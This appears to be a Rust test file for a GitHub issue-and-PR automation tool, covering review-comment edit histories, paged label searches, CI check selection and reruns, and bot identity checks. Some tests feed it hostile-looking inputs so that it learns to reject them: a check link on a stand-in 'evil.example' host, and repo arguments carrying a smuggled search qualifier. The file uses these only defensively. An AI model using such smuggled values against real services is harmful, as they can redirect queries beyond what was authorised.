    assert_eq!(got[0].inline[0].body, "touched up");
    assert_eq!(
        fake.calls(),
        vec![
            feedback_call(PR_FEEDBACK_QUERY, &[]),
            editor_call(&ids(&["PRRC_abc"]))
        ]
    );
}

fn inline_kept_given(answer: &str) -> Vec<String> {
    let inline = [edited_inline("touched up", Some("PRRC_abc"))];
    let fake = FakeTracker::answering([
        Answer::ok(feedback_reply(
            &[review_with("2026-10-04T11:00:00Z", &inline)],
            &[],
        )),
        Answer::ok(answer),
    ]);
    let got = read(&fake);
    assert_eq!(got.len(), 1, "the review stays");
    got[0].inline.iter().map(|c| c.body.clone()).collect()
}

#[test]
fn an_edited_inline_comment_with_a_cut_off_history_is_dropped_and_the_review_stays() {
    let answer = edit_nodes_reply(&[edit_node(
        "PRRC_abc",
        "rawphp",
        edit_history(3, &BY_INSTRUCTOR_ONLY),
    )]);
    assert_eq!(inline_kept_given(&answer), Vec::<String>::new());
}

#[test]
fn an_edited_inline_comment_with_a_full_page_of_edits_is_dropped_and_the_review_stays() {
    let shown: Vec<(&str, &str)> = (0..100).map(|_| (EDITED_AT, "rawphp")).collect();
    let answer = edit_nodes_reply(&[edit_node("PRRC_abc", "rawphp", edit_history(100, &shown))]);
    assert_eq!(inline_kept_given(&answer), Vec::<String>::new());
}

#[test]
fn an_edited_inline_comment_touched_by_a_bot_with_an_instructors_login_is_dropped() {
    let bot = json!({"__typename": "Bot", "login": "rawphp"});
    let rawphp = person("rawphp");
    let history = |first: &Value, second: &Value| {
        json!({
            "totalCount": 2,
            "nodes": [
                {"editedAt": EDITED_AT, "editor": first},
                {"editedAt": "2026-10-04T11:00:00Z", "editor": second},
            ],
        })
    };
    let last_editor_is_a_bot = json!({
        "id": "PRRC_abc",
        "lastEditedAt": EDITED_AT,
        "editor": bot,
        "userContentEdits": history(&bot, &rawphp),
    });
    assert_eq!(
        inline_kept_given(&edit_nodes_reply(&[last_editor_is_a_bot])),
        Vec::<String>::new()
    );
    let bot_in_the_history = json!({
        "id": "PRRC_abc",
        "lastEditedAt": EDITED_AT,
        "editor": rawphp,
        "userContentEdits": history(&rawphp, &bot),
    });
    assert_eq!(
        inline_kept_given(&edit_nodes_reply(&[bot_in_the_history])),
        Vec::<String>::new()
    );
}

#[test]
fn a_bot_as_the_last_editor_is_dropped_though_the_newest_entry_is_a_user_of_the_same_login() {
    let node = json!({
        "id": "PRRC_abc",
        "lastEditedAt": EDITED_AT,
        "editor": {"__typename": "Bot", "login": "rawphp"},
        "userContentEdits": edit_history(2, &BY_INSTRUCTOR_ONLY),
    });
    assert_eq!(
        inline_kept_given(&edit_nodes_reply(&[node])),
        Vec::<String>::new()
    );
}

#[test]
fn an_edited_inline_comment_that_is_gone_or_has_no_id_is_dropped_and_the_review_stays() {
    let inline = [
        edited_inline("gone", Some("PRRC_gone")),
        edited_inline("no id", None),
    ];
    let fake = FakeTracker::answering([
        Answer::ok(feedback_reply(
            &[review_with("2026-10-04T11:00:00Z", &inline)],
            &[],
        )),
        Answer::ok(edit_nodes_reply(&[Value::Null])),
    ]);
    let got = read(&fake);
    assert_eq!(got.len(), 1);
    assert_eq!(got[0].inline, vec![]);
    assert_eq!(
        fake.calls(),
        vec![
            feedback_call(PR_FEEDBACK_QUERY, &[]),
            editor_call(&ids(&["PRRC_gone"]))
        ]
    );
}

fn edited_inline_list(from: usize, n: usize) -> Vec<Value> {
    (0..n)
        .map(|k| {
            edited_inline(
                &format!("note {}", from + k),
                Some(&format!("E{}", from + k)),
            )
        })
        .collect()
}

fn whole_history_node(i: usize) -> Value {
    edit_node(
        &format!("E{i}"),
        "rawphp",
        edit_history(2, &BY_INSTRUCTOR_ONLY),
    )
}

#[test]
fn the_edited_inline_comments_of_every_review_are_read_with_one_extra_call() {
    let reviews = [
        review_node(
            11,
            "COMMENTED",
            "one",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &edited_inline_list(0, 3),
        ),
        review_node(
            12,
            "COMMENTED",
            "two",
            Some("2026-10-04T11:01:00Z"),
            "rawphp",
            &edited_inline_list(3, 2),
        ),
    ];
    let mut nodes: Vec<Value> = (0..5).map(whole_history_node).collect();
    nodes[1] = edit_node("E1", "stranger", edit_history(2, &BY_STRANGER));
    nodes.reverse();
    let fake = FakeTracker::answering([
        Answer::ok(feedback_reply(&reviews, &[])),
        Answer::ok(edit_nodes_reply(&nodes)),
    ]);
    let got = read(&fake);
    assert_eq!(got.len(), 2);
    let bodies =
        |at: usize| -> Vec<&str> { got[at].inline.iter().map(|c| c.body.as_str()).collect() };
    assert_eq!(bodies(0), vec!["note 0", "note 2"]);
    assert_eq!(bodies(1), vec!["note 3", "note 4"]);
    assert_eq!(
        fake.calls(),
        vec![
            feedback_call(PR_FEEDBACK_QUERY, &[]),
            editor_call(&ids(&["E0", "E1", "E2", "E3", "E4"]))
        ]
    );
}

#[test]
fn a_hundred_and_one_edited_inline_comments_are_read_with_two_extra_calls() {
    let review = review_node(
        11,
        "COMMENTED",
        "many",
        Some("2026-10-04T11:00:00Z"),
        "rawphp",
        &edited_inline_list(0, 101),
    );
    let fake = FakeTracker::answering([
        Answer::ok(feedback_reply(&[review], &[])),
        Answer::ok(edit_nodes_reply(
            &(0..100).map(whole_history_node).collect::<Vec<_>>(),
        )),
        Answer::ok(edit_nodes_reply(&[whole_history_node(100)])),
    ]);
    let got = read(&fake);
    assert_eq!(got[0].inline.len(), 101);
    let node_ids =
        |from: usize, to: usize| -> Vec<String> { (from..to).map(|i| format!("E{i}")).collect() };
    assert_eq!(
        fake.calls(),
        vec![
            feedback_call(PR_FEEDBACK_QUERY, &[]),
            editor_call(&node_ids(0, 100)),
            editor_call(&node_ids(100, 101))
        ]
    );
}

#[test]
fn a_null_entry_or_a_missing_id_drops_only_that_comment() {
    let review = review_node(
        11,
        "COMMENTED",
        "mixed",
        Some("2026-10-04T11:00:00Z"),
        "rawphp",
        &edited_inline_list(0, 4),
    );
    let fake = FakeTracker::answering([
        Answer::ok(feedback_reply(&[review], &[])),
        Answer::ok(edit_nodes_reply(&[
            whole_history_node(0),
            Value::Null,
            whole_history_node(3),
        ])),
    ]);
    let got = read(&fake);
    let bodies: Vec<&str> = got[0].inline.iter().map(|c| c.body.as_str()).collect();
    assert_eq!(bodies, vec!["note 0", "note 3"]);
}

#[test]
fn an_edited_inline_comment_of_a_review_before_since_makes_no_extra_call() {
    let inline = [edited_inline("old", Some("PRRC_old"))];
    let fake = FakeTracker::answering([Answer::ok(feedback_reply(
        &[review_with("2026-10-04T10:00:00Z", &inline)],
        &[],
    ))]);
    assert_eq!(read(&fake), vec![]);
    assert_eq!(fake.calls().len(), 1);
}

#[test]
fn an_edited_inline_comment_by_a_stranger_makes_no_extra_call() {
    let mut by_stranger = edited_inline("theirs", Some("PRRC_x"));
    by_stranger["author"] = person("stranger");
    let fake = FakeTracker::answering([Answer::ok(feedback_reply(
        &[review_with("2026-10-04T11:00:00Z", &[by_stranger])],
        &[],
    ))]);
    read(&fake);
    assert_eq!(fake.calls().len(), 1);
}

#[test]
fn a_failed_or_unreadable_edit_history_read_is_an_error() {
    let main = feedback_reply(
        &[review_with(
            "2026-10-04T11:00:00Z",
            &[edited_inline("touched up", Some("PRRC_abc"))],
        )],
        &[],
    );
    let failed = FakeTracker::answering([Answer::ok(main.as_str()), Answer::fail(1, "boom")]);
    let error = feedback_error(&failed);
    assert!(
        matches!(&error, TrackerError::Other { kind: OtherKind::Failed, message: m } if m.contains("exited with status 1: boom")),
        "{error}"
    );
    let garbled = FakeTracker::answering([
        Answer::ok(main.as_str()),
        Answer::ok(
            r#"{"data":{"nodes":[{"id":"PRRC_abc","lastEditedAt":"2026-10-04T11:05:00Z"}]}}"#,
        ),
    ]);
    assert!(is_parse(&feedback_error(&garbled)));
}

fn search_node(number: u64, labels: &[&str]) -> Value {
    json!({
        "number": number,
        "title": format!("Issue {number}"),
        "body": format!("Body of {number}"),
        "updatedAt": "2026-11-28T10:00:00Z",
        "author": {"login": "tomkaczocha"},
        "assignees": {"nodes": [{"login": "rawphp"}]},
        "labels": {"nodes": labels.iter().map(|l| json!({"name": l})).collect::<Vec<_>>()},
    })
}

fn search_page(nodes: Vec<Value>, next: Option<&str>) -> String {
    json!({"data": {
            "search": {
                "pageInfo": {"hasNextPage": next.is_some(), "endCursor": next},
                "nodes": nodes,
            },
            "rateLimit": {"cost": 2, "remaining": 4990, "limit": 5000, "resetAt": "2026-11-28T11:00:00Z"},
        }})
        .to_string()
}

fn at(seconds: u64) -> std::time::Duration {
    std::time::Duration::from_secs(seconds)
}

#[test]
fn snapshot_sends_one_search_naming_every_factory_label_and_reads_each_issue() {
    let fake = FakeTracker::answering([Answer::ok(search_page(
        vec![search_node(5, &["factory:ready", "phase:1"])],
        None,
    ))]);
    let read = snapshot(&fake, REPO, at(7)).unwrap();
    let calls = fake.calls();
    assert_eq!(calls.len(), 1, "{calls:?}");
    assert_eq!(calls[0][..2], args(&["api", "graphql"])[..]);
    let query = calls[0]
        .iter()
        .find_map(|arg| arg.strip_prefix("query="))
        .unwrap();
    for part in [
        "search(type: ISSUE, first: 100, after: $after, query: $q)",
        "pageInfo { hasNextPage endCursor }",
        "number title body updatedAt author { login } assignees(first: 10) { nodes { login } } labels(first: 30) { nodes { name } }",
        "rateLimit { cost remaining limit resetAt }",
    ] {
        assert!(query.contains(part), "{part}: {query}");
    }
    let q = format!(
        "q=repo:{REPO} is:issue is:open label:factory:ready,factory:triage,factory:needs-info,factory:building,factory:pr-open,factory:stuck,factory:proposed"
    );
    assert!(calls[0].contains(&q), "{:?}", calls[0]);
    assert!(
        !calls[0].iter().any(|arg| arg.starts_with("after=")),
        "the first page asks for no cursor: {:?}",
        calls[0]
    );
    assert_eq!(read.read_at, at(7));
    assert!(!read.cut);
    assert_eq!(
        read.issues,
        vec![SnapshotIssue {
            number: 5.into(),
            title: "Issue 5".into(),
            body: "Body of 5".into(),
            updated_at: "2026-11-28T10:00:00Z".into(),
            author: Some("tomkaczocha".into()),
            assignees: vec!["rawphp".into()],
            labels: vec!["factory:ready".into(), "phase:1".into()],
        }]
    );
    assert_eq!(read.issue(5), read.issues.first());
    assert_eq!(read.issue(6), None);
}

#[test]
fn snapshot_asks_for_the_labels_in_the_order_its_query_always_named_them() {
    assert_eq!(
        snapshot_labels(),
        "factory:ready,factory:triage,factory:needs-info,factory:building,\
             factory:pr-open,factory:stuck,factory:proposed"
    );
}

#[test]
fn snapshot_names_every_factory_label_but_none_other() {
    let names: Vec<&str> = SNAPSHOT_STATES.map(State::label).to_vec();
    let mut every: Vec<&str> = State::ALL.iter().map(|state| state.label()).collect();
    every.sort_unstable();
    let mut sorted = names.clone();
    sorted.sort_unstable();
    assert_eq!(sorted, every);
}

#[test]
fn snapshot_reads_every_page_by_its_cursor_as_one_read() {
    let fake = FakeTracker::answering([
        Answer::ok(search_page(
            vec![search_node(5, &["factory:ready"])],
            Some("c1"),
        )),
        Answer::ok(search_page(vec![search_node(6, &["factory:triage"])], None)),
    ]);
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    let calls = fake.calls();
    assert_eq!(calls.len(), 2, "{calls:?}");
    assert!(calls[1].contains(&"after=c1".to_string()), "{:?}", calls[1]);
    assert_eq!(
        read.issues.iter().map(|i| i.number).collect::<Vec<_>>(),
        vec![5, 6]
    );
    assert!(!read.cut);
}

#[test]
fn snapshot_reads_at_most_ten_pages_and_more_left_cuts_every_state() {
    let fake = FakeTracker::new();
    for n in 0..11 {
        fake.then(Answer::ok(search_page(
            vec![search_node(n, &["factory:ready"])],
            Some(&format!("c{n}")),
        )));
    }
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    assert_eq!(fake.calls().len(), SNAPSHOT_PAGES);
    assert_eq!(SNAPSHOT_PAGES, 10);
    assert!(read.cut);
    for state in State::ALL {
        assert!(read.listing(state).cut, "{state:?}");
    }
}

#[test]
fn snapshot_of_exactly_ten_pages_with_none_left_is_not_cut() {
    let fake = FakeTracker::new();
    for n in 0..SNAPSHOT_PAGES as u64 {
        let next = (n + 1 < SNAPSHOT_PAGES as u64).then(|| format!("c{n}"));
        fake.then(Answer::ok(search_page(
            vec![search_node(n, &["factory:ready"])],
            next.as_deref(),
        )));
    }
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    assert_eq!(fake.calls().len(), SNAPSHOT_PAGES);
    assert!(!read.cut);
    assert_eq!(read.issues.len(), SNAPSHOT_PAGES);
}

#[test]
fn snapshot_with_a_page_that_says_more_but_names_no_cursor_is_a_parse_error() {
    let fake = FakeTracker::answering([Answer::ok(
        json!({"data": {
            "search": {"pageInfo": {"hasNextPage": true, "endCursor": null}, "nodes": []},
            "rateLimit": null,
        }})
        .to_string(),
    )]);
    let error = snapshot(&fake, REPO, at(0)).unwrap_err();
    assert!(is_parse(&error), "{error}");
}

#[test]
fn snapshot_keeps_an_issue_two_pages_both_name_once_and_skips_what_is_not_an_issue() {
    let fake = FakeTracker::answering([
        Answer::ok(search_page(
            vec![search_node(5, &["factory:ready"]), json!({})],
            Some("c1"),
        )),
        Answer::ok(search_page(vec![search_node(5, &["factory:ready"])], None)),
    ]);
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    assert_eq!(
        read.issues.iter().map(|i| i.number).collect::<Vec<_>>(),
        vec![5]
    );
}

#[test]
fn snapshot_reads_an_issue_with_no_author_or_body() {
    let mut node = search_node(5, &["factory:ready"]);
    node["author"] = Value::Null;
    node["body"] = json!("");
    let fake = FakeTracker::answering([Answer::ok(search_page(vec![node], None))]);
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    assert_eq!(read.issues[0].author, None);
    assert_eq!(read.issues[0].body, "");
}

#[test]
fn snapshot_of_a_repo_not_written_as_owner_name_calls_nothing() {
    for repo in [
        "softfac",
        "rawphp/softfac label:x",
        "rawphp/soft fac",
        "a/b/c",
    ] {
        let fake = FakeTracker::new();
        let error = snapshot(&fake, repo, at(0)).unwrap_err();
        assert!(
            matches!(
                error,
                TrackerError::Other {
                    kind: OtherKind::InvalidArgument,
                    ..
                }
            ),
            "{repo}: {error}"
        );
        assert!(fake.calls().is_empty(), "{repo}");
    }
}

#[test]
fn snapshot_that_is_not_a_search_answer_is_a_parse_error() {
    let fake = FakeTracker::answering([Answer::ok("{\"data\": {}}")]);
    let error = snapshot(&fake, REPO, at(0)).unwrap_err();
    assert!(is_parse(&error), "{error}");
}

#[test]
fn snapshot_records_the_label_writes_the_tracker_counted_for_the_repo_before_the_search() {
    let fake = FakeTracker::new();
    let edit = args(&[
        "issue",
        "edit",
        "5",
        "--repo",
        REPO,
        "--add-label",
        "factory:triage",
    ]);
    fake.on(edit.clone(), Answer::ok(""))
        .on(edit.clone(), Answer::ok(""));
    fake.gh(&edit).unwrap();
    fake.gh(&edit).unwrap();
    fake.then(Answer::ok(search_page(vec![], None)));
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    assert_eq!(read.label_writes, 2);
}

#[test]
fn a_snapshot_lists_each_state_from_its_label_and_an_issue_with_two_in_both() {
    let fake = FakeTracker::answering([Answer::ok(search_page(
        vec![
            search_node(5, &["factory:ready"]),
            search_node(6, &["factory:triage"]),
            search_node(7, &["factory:ready", "factory:triage", "postponed"]),
        ],
        None,
    ))]);
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    let numbers = |state: State| -> Vec<IssueKey> {
        read.listing(state).items.iter().map(|i| i.number).collect()
    };
    assert_eq!(numbers(State::Ready), vec![5, 7]);
    assert_eq!(numbers(State::Triage), vec![6, 7]);
    assert!(numbers(State::Building).is_empty());
    assert_eq!(
        read.listing(State::Ready).items[1],
        IssueSummary {
            number: 7.into(),
            title: "Issue 7".into(),
            assignees: vec!["rawphp".into()],
            labels: vec![
                "factory:ready".into(),
                "factory:triage".into(),
                "postponed".into()
            ],
        }
    );
    assert!(!read.listing(State::Ready).cut);
}

#[test]
fn a_state_past_the_limit_is_cut_and_the_others_are_not() {
    let fake = FakeTracker::answering([
        Answer::ok(search_page(
            (1..=100)
                .map(|n| search_node(n, &["factory:stuck"]))
                .collect(),
            Some("c1"),
        )),
        Answer::ok(search_page(
            (101..=200)
                .map(|n| search_node(n, &["factory:stuck"]))
                .collect(),
            Some("c2"),
        )),
        Answer::ok(search_page(
            vec![
                search_node(201, &["factory:stuck"]),
                search_node(202, &["factory:ready"]),
            ],
            None,
        )),
    ]);
    let read = snapshot(&fake, REPO, at(0)).unwrap();
    let stuck = read.listing(State::Stuck);
    assert!(stuck.cut);
    assert_eq!(stuck.items.len(), LIST_LIMIT);
    assert_eq!(
        stuck.items.iter().map(|i| i.number).collect::<Vec<_>>(),
        (1..=200).collect::<Vec<u64>>()
    );
    let ready = read.listing(State::Ready);
    assert!(!ready.cut);
    assert_eq!(ready.items.len(), 1);
}

#[test]
fn a_snapshots_age_is_read_on_the_clock_it_was_read_on() {
    let read = IssueSnapshot {
        read_at: at(30),
        label_writes: 0,
        issues: vec![],
        cut: false,
    };
    assert_eq!(read.age(at(90)), at(60));
    assert_eq!(read.age(at(10)), at(0), "a clock behind the read is no age");
}

mod merge_reads;

mod an_instructor_wrote;

mod check_selection {
    use super::*;

    type Reader = fn(&FakeTracker, &[String]) -> Vec<CheckStatus>;

    const FIRST: &str = "https://github.com/rawphp/softfac/actions/runs/77/job/501";
    const SECOND: &str = "https://github.com/rawphp/softfac/actions/runs/78/job/502";

    fn readers() -> [(Vec<String>, Reader); 2] {
        [
            (checks_call(), |fake, wanted| {
                checks(fake, REPO, BASE_SHA, wanted).unwrap()
            }),
            (actions_call(), |fake, wanted| {
                actions_checks(fake, REPO, BASE_SHA, wanted).unwrap()
            }),
        ]
    }

    fn linked(name: &str, conclusion: &str, url: &str) -> Value {
        with_url(actions_run(name, "completed", Some(conclusion)), url.into())
    }

    fn status(name: &str, state: CheckState, conclusion: &str, url: Option<&str>) -> CheckStatus {
        CheckStatus {
            name: name.into(),
            state,
            conclusion: conclusion.into(),
            url: url.map(str::to_owned),
        }
    }

    #[test]
    fn the_first_of_the_highest_ranked_runs_decides_each_name_asked() {
        const OTHER: &str = "https://evil.example/runs/3";
        let runs: Vec<RawCheckRun> = serde_json::from_value(json!([
            linked("gate", "success", SECOND),
            linked("lint", "failure", FIRST),
            linked("lint", "cancelled", SECOND),
            linked("gate", "failure", FIRST),
            linked("docs", "failure", OTHER),
            linked("docs", "failure", FIRST),
        ]))
        .unwrap();
        let gate = status("gate", CheckState::Failed, "failure", Some(FIRST));
        let lint = status("lint", CheckState::Failed, "failure", Some(FIRST));
        let docs = status("docs", CheckState::Failed, "failure", None);
        let none = status("none", CheckState::Missing, "", None);
        let wanted = names(&["lint", "none", "gate", "docs", "lint", "none"]);
        for outcome in [check_outcome, actions_outcome] {
            assert_eq!(
                select_checks(&wanted, &runs, outcome),
                [&lint, &none, &gate, &docs, &lint, &none].map(Clone::clone)
            );
        }
    }

    #[test]
    fn both_readers_answer_repeated_and_missing_names_in_the_order_asked() {
        for (call, read) in readers() {
            let fake = FakeTracker::answering([Answer::ok(page(&[
                linked("lint", "success", SECOND),
                linked("gate", "success", FIRST),
            ]))]);
            let gate = status("gate", CheckState::Passed, "success", Some(FIRST));
            let none = status("none", CheckState::Missing, "", None);
            let lint = status("lint", CheckState::Passed, "success", Some(SECOND));
            assert_eq!(
                read(&fake, &names(&["gate", "none", "lint", "gate", "none"])),
                vec![gate.clone(), none.clone(), lint, gate, none]
            );
            assert_eq!(fake.calls(), vec![call]);
        }
    }

    #[test]
    fn both_readers_ask_for_the_rerun_of_the_first_equal_failure_once_per_name_asked() {
        let attempt = |path: &str| {
            args(&[
                "api",
                &format!("repos/rawphp/softfac/actions/{path}"),
                "--jq",
                "{status, run_attempt}",
            ])
        };
        for (call, read) in readers() {
            let fake = FakeTracker::answering([
                Answer::ok(page(&[
                    linked("gate", "success", SECOND),
                    linked("gate", "failure", FIRST),
                    linked("gate", "cancelled", SECOND),
                ])),
                Answer::ok(r#"{"status":"queued","run_attempt":2}"#),
                Answer::ok(r#"{"status":"completed","run_attempt":1}"#),
                Answer::ok(r#"{"status":"completed","run_attempt":1}"#),
            ]);
            let pending = status("gate", CheckState::Pending, "queued", Some(FIRST));
            assert_eq!(
                read(&fake, &names(&["gate", "gate"])),
                vec![pending.clone(), pending]
            );
            assert_eq!(
                fake.calls(),
                vec![
                    call,
                    attempt("runs/77"),
                    attempt("jobs/501"),
                    attempt("jobs/501")
                ]
            );
        }
    }

    #[test]
    fn a_neutral_run_passes_for_every_app_and_fails_for_actions() {
        let states = readers().map(|(_, read)| {
            let fake = FakeTracker::answering([Answer::ok(page(&[
                linked("gate", "success", "https://github.com/x/y/runs/1"),
                linked("gate", "neutral", "https://github.com/x/y/runs/2"),
            ]))]);
            read(&fake, &names(&["gate"])).remove(0)
        });
        let link = |run: &str| format!("https://github.com/x/y/runs/{run}");
        assert_eq!(
            states,
            [
                status("gate", CheckState::Passed, "success", Some(&link("1"))),
                status("gate", CheckState::Failed, "neutral", Some(&link("2"))),
            ]
        );
    }

    #[test]
    fn a_run_another_app_made_never_wins_an_actions_check_at_any_rank() {
        for (state, conclusion) in [
            (CheckState::Passed, "success"),
            (CheckState::Missing, "skipped"),
            (CheckState::Failed, "failure"),
        ] {
            let ours = linked("gate", conclusion, "https://github.com/x/y/runs/2");
            for app in [Some(99), None] {
                let theirs = [
                    app_run("gate", "completed", Some("failure"), app),
                    app_run("gate", "in_progress", None, app),
                ];
                let got = actions_gate(&[theirs[0].clone(), ours.clone(), theirs[1].clone()]);
                let url = Some("https://github.com/x/y/runs/2");
                assert_eq!(got, status("gate", state, conclusion, url), "{app:?}");
            }
        }
    }
}

mod actions_rerun {
    use super::*;

    const FIRST: &str = "https://github.com/rawphp/softfac/actions/runs/77/job/501";
    const SECOND: &str = "https://github.com/rawphp/softfac/actions/runs/77/job/502";

    fn gate_at(status: &str, conclusion: Option<&str>, url: &str) -> Value {
        json!({
            "name": "gate",
            "status": status,
            "conclusion": conclusion,
            "html_url": url,
            "app_id": ACTIONS_APP_ID,
        })
    }

    fn run_call() -> Vec<String> {
        args(&[
            "api",
            "repos/rawphp/softfac/actions/runs/77",
            "--jq",
            "{status, run_attempt}",
        ])
    }

    fn job_call() -> Vec<String> {
        args(&[
            "api",
            "repos/rawphp/softfac/actions/jobs/501",
            "--jq",
            "{status, run_attempt}",
        ])
    }

    fn attempt(status: &str, run_attempt: u64) -> Answer {
        Answer::ok(json!({"status": status, "run_attempt": run_attempt}).to_string())
    }

    fn red_with(run: Answer, job: Answer) -> FakeTracker {
        let fake = FakeTracker::new();
        fake.on(
            actions_call(),
            Answer::ok(page(&[gate_at("completed", Some("failure"), FIRST)])),
        );
        fake.on(run_call(), run);
        fake.on(job_call(), job);
        fake
    }

    fn gate_of(fake: &FakeTracker) -> CheckStatus {
        actions_checks(fake, REPO, BASE_SHA, &names(&["gate"]))
            .unwrap()
            .remove(0)
    }

    #[test]
    fn a_failed_check_whose_run_has_a_later_attempt_in_progress_reads_pending() {
        let fake = red_with(attempt("in_progress", 2), attempt("completed", 1));
        let got = gate_of(&fake);
        assert_eq!(got.state, CheckState::Pending);
        assert_eq!(got.conclusion, "in_progress");
        assert_eq!(got.url.as_deref(), Some(FIRST));
        assert_eq!(fake.calls(), vec![actions_call(), run_call(), job_call()]);
    }

    #[test]
    fn a_failed_check_whose_run_has_a_later_attempt_queued_reads_pending() {
        let fake = red_with(attempt("queued", 2), attempt("completed", 1));
        assert_eq!(gate_of(&fake).state, CheckState::Pending);
    }

    #[test]
    fn red_then_a_later_attempt_in_progress_then_green_reads_failed_pending_passed() {
        let fake = FakeTracker::new();
        fake.on(
            actions_call(),
            Answer::ok(page(&[gate_at("completed", Some("failure"), FIRST)])),
        );
        fake.on(
            actions_call(),
            Answer::ok(page(&[gate_at("completed", Some("failure"), FIRST)])),
        );
        fake.on(
            actions_call(),
            Answer::ok(page(&[gate_at("completed", Some("success"), SECOND)])),
        );
        fake.on(run_call(), attempt("completed", 1));
        fake.on(run_call(), attempt("in_progress", 2));
        fake.on(job_call(), attempt("completed", 1));
        fake.on(job_call(), attempt("completed", 1));
        assert_eq!(gate_of(&fake).state, CheckState::Failed);
        assert_eq!(gate_of(&fake).state, CheckState::Pending);
        assert_eq!(gate_of(&fake).state, CheckState::Passed);
    }

    #[test]
    fn a_failed_check_whose_run_is_still_on_its_attempt_stays_failed() {
        let fake = red_with(attempt("in_progress", 1), attempt("completed", 1));
        let got = gate_of(&fake);
        assert_eq!(got.state, CheckState::Failed);
        assert_eq!(got.conclusion, "failure");
    }

    #[test]
    fn a_failed_check_whose_run_completed_stays_failed() {
        let fake = red_with(attempt("completed", 2), attempt("completed", 1));
        assert_eq!(gate_of(&fake).state, CheckState::Failed);
    }

    #[test]
    fn a_failed_check_whose_run_or_job_cannot_be_read_stays_failed() {
        let fake = red_with(
            Answer::fail(1, "HTTP 403: Resource not accessible"),
            attempt("completed", 1),
        );
        assert_eq!(gate_of(&fake).state, CheckState::Failed);
        let fake = red_with(
            attempt("in_progress", 2),
            Answer::fail(1, "HTTP 404: Not Found"),
        );
        assert_eq!(gate_of(&fake).state, CheckState::Failed);
    }

    #[test]
    fn a_failed_check_whose_page_is_not_a_job_of_this_repo_asks_nothing_more() {
        for url in [
            "https://github.com/someone/else/actions/runs/77/job/501",
            "https://github.com/rawphp/softfac/actions/runs/77/job/gate",
            "https://github.com/rawphp/softfac/runs/501",
        ] {
            let fake = FakeTracker::answering([Answer::ok(page(&[gate_at(
                "completed",
                Some("failure"),
                url,
            )]))]);
            assert_eq!(gate_of(&fake).state, CheckState::Failed, "{url}");
            assert_eq!(fake.calls().len(), 1, "{url}");
        }
    }

    #[test]
    fn a_failed_check_and_a_later_attempt_read_by_every_app_reads_pending() {
        let fake = FakeTracker::new();
        fake.on(
            checks_call(),
            Answer::ok(page(&[json!({
                "name": "gate",
                "status": "completed",
                "conclusion": "failure",
                "html_url": FIRST,
            })])),
        );
        fake.on(run_call(), attempt("in_progress", 2));
        fake.on(job_call(), attempt("completed", 1));
        let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"]))
            .unwrap()
            .remove(0);
        assert_eq!(got.state, CheckState::Pending);
    }
}

mod factory_identity {
    use super::*;

    const BOT: &str = "acme-foundry[bot]";

    fn identity() -> FactoryIdentity {
        FactoryIdentity {
            logins: vec!["second".into(), "first".into()],
            bots: vec![BOT.into()],
        }
    }

    #[test]
    fn the_acting_login_is_the_factory_in_any_case() {
        let identity = identity();
        for login in ["second", "Second", "SECOND"] {
            assert!(identity.is_factory(login, None), "{login}");
            assert!(identity.is_factory(login, Some("User")), "{login}");
            assert!(identity.is_own_comment(Some(login)), "{login}");
            assert!(identity.is_own_login(login), "{login}");
        }
    }

    #[test]
    fn an_earlier_login_the_factory_fell_back_from_is_still_the_factory() {
        let identity = identity();
        for login in ["first", "FIRST"] {
            assert!(identity.is_factory(login, None), "{login}");
            assert!(identity.is_own_comment(Some(login)), "{login}");
            assert!(identity.is_own_login(login), "{login}");
        }
    }

    #[test]
    fn the_projects_app_bot_is_the_factory_in_each_spelling_but_is_no_assignee() {
        let identity = identity();
        assert!(identity.is_factory(BOT, None));
        assert!(identity.is_factory("ACME-Foundry[bot]", None));
        assert!(identity.is_factory("app/acme-foundry", None));
        assert!(identity.is_factory("acme-foundry", Some("Bot")));
        assert!(!identity.is_factory("acme-foundry", Some("User")));
        assert!(!identity.is_factory("acme-foundry", None));
        assert!(identity.is_own_comment(Some(BOT)));
        assert!(!identity.is_own_login(BOT));
        let no_app = FactoryIdentity {
            bots: Vec::new(),
            ..identity
        };
        assert!(!no_app.is_factory(BOT, None));
        assert!(!no_app.is_own_comment(Some(BOT)));
    }

    #[test]
    fn a_login_read_as_a_bot_is_not_the_factory_by_its_name() {
        let identity = identity();
        assert!(!identity.is_factory("first", Some("Bot")));
        assert!(!identity.is_factory("second", Some("Bot")));
    }

    #[test]
    fn a_deleted_author_is_never_the_factory() {
        assert!(!identity().is_own_comment(None));
    }

    #[test]
    fn any_other_login_or_app_is_not_the_factory() {
        let identity = identity();
        for login in ["mallory", "firstly", "app/other-app", "other-app[bot]", ""] {
            assert!(!identity.is_factory(login, None), "{login}");
            assert!(!identity.is_own_comment(Some(login)), "{login}");
            assert!(!identity.is_own_login(login), "{login}");
        }
    }

    #[test]
    fn a_claims_removal_of_ready_by_an_earlier_login_is_the_factorys() {
        let identity = FactoryIdentity {
            logins: vec!["second".into(), PROJECT.into()],
            bots: Vec::new(),
        };
        let mut events = vec![labeled(LABELED, "tom", READY)];
        events.extend(swap_by(AFTER, PROJECT));
        let issue = issue_of(events, &[], None, None);
        assert_eq!(
            judge_claimed_approval(&issue, READY, &identity, &names(&["tom"])),
            approved(LABELED, "tom")
        );
        let stranger = FactoryIdentity {
            logins: vec!["second".into()],
            bots: Vec::new(),
        };
        assert_ne!(
            judge_claimed_approval(&issue, READY, &stranger, &names(&["tom"])),
            approved(LABELED, "tom")
        );
    }
}
